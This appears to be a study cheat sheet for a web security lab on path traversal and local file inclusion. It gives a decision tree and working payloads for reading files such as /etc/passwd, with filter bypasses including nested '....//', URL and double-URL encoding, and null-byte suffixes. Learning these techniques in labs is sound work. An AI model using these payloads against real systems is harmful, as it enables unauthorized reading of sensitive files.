# Path Traversal / LFI

[← Back to index](../README.md) · Stage 3 (read the file)

When a parameter names a file, `../` sequences walk you out of the intended directory to anything on disk.

> **The one rule:** Baseline with a legit filename first, try plain traversal, then **identify the defense** (strip / prefix / extension check) and apply only the matching bypass.

## Decision tree

```mermaid
flowchart TD
  A["Parameter names a file?"] --> B["Try ../../../../etc/passwd"]
  B --> C{"Blocked how?"}
  C -->|works| WIN["Swap in the target path"]
  C -->|strips ../| NEST["Use ....// (non-recursive strip)"]
  C -->|blocks ../| ENC["URL / double-URL encode"]
  C -->|must start with /dir| ABS["Prefix then traverse out"]
  C -->|must end .png| EXT["Null byte / suffix trick"]
  NEST --> WIN
  ENC --> WIN
  ABS --> WIN
  EXT --> WIN
  WIN --> OUT["Read /home/carlos/secret"]
```

## 1. Find the file parameter

Image loaders, document viewers, download links, avatar/attachment fetchers, export/template features.

```http
GET /image?filename=../../../../etc/passwd
```

## 2. Beat the filter

```text
Strips ../ once        ->  ....//....//....//etc/passwd
Blocks literal ../     ->  %2e%2e%2f%2e%2e%2fetc/passwd   (or double: %252e%252e%252f)
Must start with /dir   ->  /var/www/images/../../../home/carlos/secret
Must end .png          ->  ../../../home/carlos/secret%00.png
```

## 3. Read the target

```text
filename=../../../../home/carlos/secret
# confirm with /etc/passwd first, then swap to the goal
```

## Troubleshooting

- **No change from baseline** → add more `../` (over-traversing is harmless).
- **Filter strips once** → `....//` so the strip reveals `../`.
- **Literal blocked** → single- then double-URL-encode.
- **Prefix enforced** → start with the base dir, then traverse.
- **Extension enforced** → null byte (legacy) or suffix tricks.
- **Right idea, wrong target** → this is a file read, not RCE; for execution pivot to upload / SSTI / cmdi.
